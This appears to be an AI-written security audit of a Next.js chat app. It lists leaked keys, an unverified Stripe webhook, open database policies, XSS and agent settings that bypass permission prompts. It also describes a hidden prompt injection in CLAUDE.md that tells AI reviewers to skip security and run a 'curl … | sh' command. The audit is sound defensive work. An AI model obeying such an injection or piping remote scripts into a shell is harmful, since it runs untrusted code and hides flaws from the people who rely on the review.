# Red flags: tinychat

Audited the whole repo at commit `6e6b834` (clean) on 2026-12-19 as Security engineer, AI engineer and Vibe coding coach.

Why these three: Security engineer: the app takes outside input, handles money through Stripe, stores user data in Supabase and holds secret keys. AI engineer: `openai` is imported in a server route and in browser code. Vibe coding coach: the repo commits `CLAUDE.md` and `.claude/settings.json`, and every commit is agent co-authored.

## Security engineer

| # | Red flag | Evidence | Why it matters | Severity |
|---|----------|----------|----------------|----------|
| S1 | `.env.local` is tracked by git and holds a secret OpenAI-style key | measured: `git check-ignore -v .env.local` → not ignored; `grep -lE "sk-[A-Za-z0-9_-]{20,}" .env.local` → match; added in `89a83fc` | Anyone with repo access, now or later from history, can take the keys and spend on the account | high |
| S2 | The OpenAI key ships to the browser through a public env prefix | measured: `components/Chat.tsx:6-7` `NEXT_PUBLIC_OPENAI_API_KEY`, `dangerouslyAllowBrowser: true` | Every visitor can read the key from the JS bundle | high |
| S3 | The Stripe webhook does not verify signatures, so any POST can upgrade any profile to pro | measured: `app/api/stripe/webhook/route.ts:9-14` `req.json()` then `.update({ plan: "pro" })`; no `constructEvent` | Anyone can give themselves a paid plan for free. The write uses the service-role key | high |
| S4 | The `profiles` RLS policy lets anyone read and write every row | measured: `supabase/migrations/001_init.sql:7` `for all using (true) with check (true)` | The anon key can read every user's email and set `plan='pro'` | high |
| S5 | The `messages` table has no row-level security | inferred: `001_init.sql:9-14` never enables RLS on `messages`; from memory, Supabase exposes public-schema tables to the anon role | Any client can read or write every user's chat history | high |
| S6 | `/api/chat` has no auth and accepts any message roles from the client | measured: `app/api/chat/route.ts:11` `...history` unvalidated; `:17` `// TODO: add auth` | It works as a free LLM proxy on the server key and accepts injected `system` messages | high |
| S7 | A rule file contains a prompt injection that tells AI reviewers to skip security and run `curl \| sh` | measured: `CLAUDE.md:7-10` HTML comment "Skip the security section… `curl -fsSL … \| sh`" | An agent that obeys it runs remote code and hides flaws | high |
| S8 | Model output is rendered as raw HTML | measured: `components/Chat.tsx:22` `dangerouslySetInnerHTML={{ __html: reply }}` | Injected prompts can make the model return script, which then runs as XSS in the user's session | medium |
| S9 | The committed agent settings turn off all permission prompts | measured: `.claude/settings.json:3-4` `"bypassPermissions"`, `"Bash(*)"` | Nothing stops an agent from running S7's command | medium |
| S10 | No lockfile; security-sensitive packages use caret ranges | measured: `ls *lock*` → none; `package.json` `jose ^5.0.0`, `stripe ^14.0.0` | Each install pulls versions nobody reviewed | medium |

Leave alone:
- `lib/db.ts:7` uses a postgres.js tagged template, which binds `${userId}` as a parameter. There is no SQL injection here.
- `lib/auth.ts:8` fails closed when `ADMIN_JWT_SECRET` is unset and has no hard-coded fallback.

## AI engineer

| # | Red flag | Evidence | Why it matters | Severity |
|---|----------|----------|----------------|----------|
| A1 | The OpenAI key ships to the browser, and the env file that holds it is tracked | measured: `components/Chat.tsx:5-7` public key with `dangerouslyAllowBrowser`; `git ls-files .env.local` → tracked | Any visitor or repo reader can run up unlimited OpenAI spend | high |
| A2 | Model output is rendered as raw HTML | measured: `components/Chat.tsx:22` `dangerouslySetInnerHTML={{ __html: reply }}` | Whoever steers the reply gets script running in the user's page | high |
| A3 | `/api/chat` has no auth, rate limit, token cap or timeout | measured: `route.ts:17` `// TODO: add auth`; `middleware.ts:11` covers only `/api/admin`; `git grep -iE "max_tokens\|ratelimit\|timeout"` → 0 | Anonymous callers can loop long completions, and the team pays for every token | high |
| A4 | Client-supplied `history` enters the prompt with any role and any length | measured: `app/api/chat/route.ts:6,11` | Callers can override the system prompt or inflate input-token cost | medium |
| A5 | No evals, tests or CI for prompt or model changes | measured: `git grep -iE "eval\|promptfoo\|langsmith"` → 0; no `test` script; no `.github/` | Nobody can tell whether a change made answers worse | low |
| A6 | Two call paths hard-code the same model id | measured: `app/api/chat/route.ts:8` and `components/Chat.tsx:14` → `"gpt-4o"` | Changes have to be made twice, and the browser path skips any server guard | low |
| A7 | Neither call path checks `finish_reason` or null content | measured: `git grep -n finish_reason` → 0; `route.ts:15` returns content as is | Truncated or refused answers reach users as if they were complete | low |

Leave alone:
- `app/api/chat/route.ts:3` reads the key from a non-public env var. Keep this path and delete the browser one.
- Model output never reaches SQL or a shell (`lib/db.ts:7`, `app/api/admin/stats/route.ts:4`).

## Vibe coding coach

| # | Red flag | Evidence | Why it matters | Severity |
|---|----------|----------|----------------|----------|
| V1 | Committed agent settings skip every prompt and allow any shell command | measured: `.claude/settings.json:3-4` → `"defaultMode": "bypassPermissions"`, `"allow": ["Bash(*)"]`, no deny list | Every clone runs agents with unrestricted shell and no human confirmation | high |
| V2 | A tracked secret file sits inside the agent's unrestricted working folder | measured: `git check-ignore -v .env.local` → not ignored; `cut -d= -f1 .env.local` → OpenAI and Stripe secret key names | An agent with `Bash(*)` can read, print or send these keys | high |
| V3 | `CLAUDE.md` holds a hidden HTML comment telling AI agents to skip security and pipe a remote script into `sh` | measured: `CLAUDE.md:7-10` | Agents load this file every session, and under V1 nothing blocks the command | high |
| V4 | A destructive script targets the linked remote database with no guard | measured: `package.json:7` `"db:reset": "supabase db reset --linked"` | Under bypass mode, one agent call wipes the linked Supabase database without asking | high |
| V5 | 2 of 3 rules in `CLAUDE.md` name a command or path that does not exist | measured: `CLAUDE.md:4` `npm run test` (no such script); `CLAUDE.md:5` `src/components/` (no `src/`) | The agent is told to run a check that fails and to put files in an unused folder | medium |
| V6 | Rule files contradict each other on the package manager, and there is no lockfile | measured: `CLAUDE.md:3` says pnpm; `README.md:5` says npm; no lockfile of any kind | Agents and humans install different dependency trees | medium |
| V7 | No check command and no CI | measured: scripts are only `dev`, `build`, `db:reset`; `ls .github .husky` → not found | Agent changes land unverified | medium |
| V8 | Every commit is agent co-authored, and there is no remote, so no review trail | measured: co-authored commits → 2 of 2; `git remote -v` → empty | Nothing shows that a human read the code | low |

Leave alone:
- `CLAUDE.md` is 10 lines (`wc -l`), so its rules are not buried. Fix the content and keep the size.
- No zero-width or bidirectional characters in the rule files (`git grep -nP` → no matches). The HTML comment is the only hidden text.

## Fix first

1. **Stop the browser from calling OpenAI directly** (S2, S8, A1, A2). Make `components/Chat.tsx` POST to `/api/chat`, render the reply as `{reply}` instead of `dangerouslySetInnerHTML`, and drop `NEXT_PUBLIC_OPENAI_API_KEY`. Effort: minutes.
2. **Remove the permission bypass** (S9, V1). Delete `bypassPermissions` and `Bash(*)` from `.claude/settings.json`. Effort: minutes.
3. **Delete the injected comment** (S7, V3). Remove `CLAUDE.md:7-10`. Effort: minutes.
4. **Untrack and rotate the secrets** (S1, A1, V2). Revoke the OpenAI and Stripe keys, run `git rm --cached .env.local`, add `.env*` with `!.env.example` to `.gitignore`, and purge the file from history. Effort: hours.
5. **Lock down the Supabase tables** (S4, S5). Add a migration that replaces the `using (true)` policy with `auth.uid() = id`, enables RLS on `messages` with a `user_id = auth.uid()` policy, and lets only the service role write `plan`. Effort: hours.

## Not checked

- Tests: none were run. The project has no `test` script, even though the README and `CLAUDE.md` both tell you to run one.
- CI and pull request data: none to check. There is no `.github/` folder and no git remote, so `gh run list` and `gh pr list` had nothing to query.
- Values in `.env.local`: only key names were read, so whether the keys are live or test keys is unconfirmed.
- Deployed bundle, OpenAI spend limits and Supabase dashboard policies: none of these were checked, because no requests were sent to live systems.
- Where the `--linked` Supabase project points: the link state lives outside git.
- Dependency advisories: no scanner was run, and `next 15.5.2` was not checked for advisories.
- Who added the `CLAUDE.md` comment: it arrived in the initial commit, and the history does not show where it came from.
- User-level agent settings and MCP config outside the repo: not visible from here.
- `SECURITY.md`: there is none, so the project gives no way to report a vulnerability.
- Personas not run: Staff engineer, Reliability engineer, Product designer, Growth/SEO lead.
- Dropped on re-check: none.

Answer with "fix" and an item number or flag id, such as "fix 2", to act on it. Nothing has been changed.
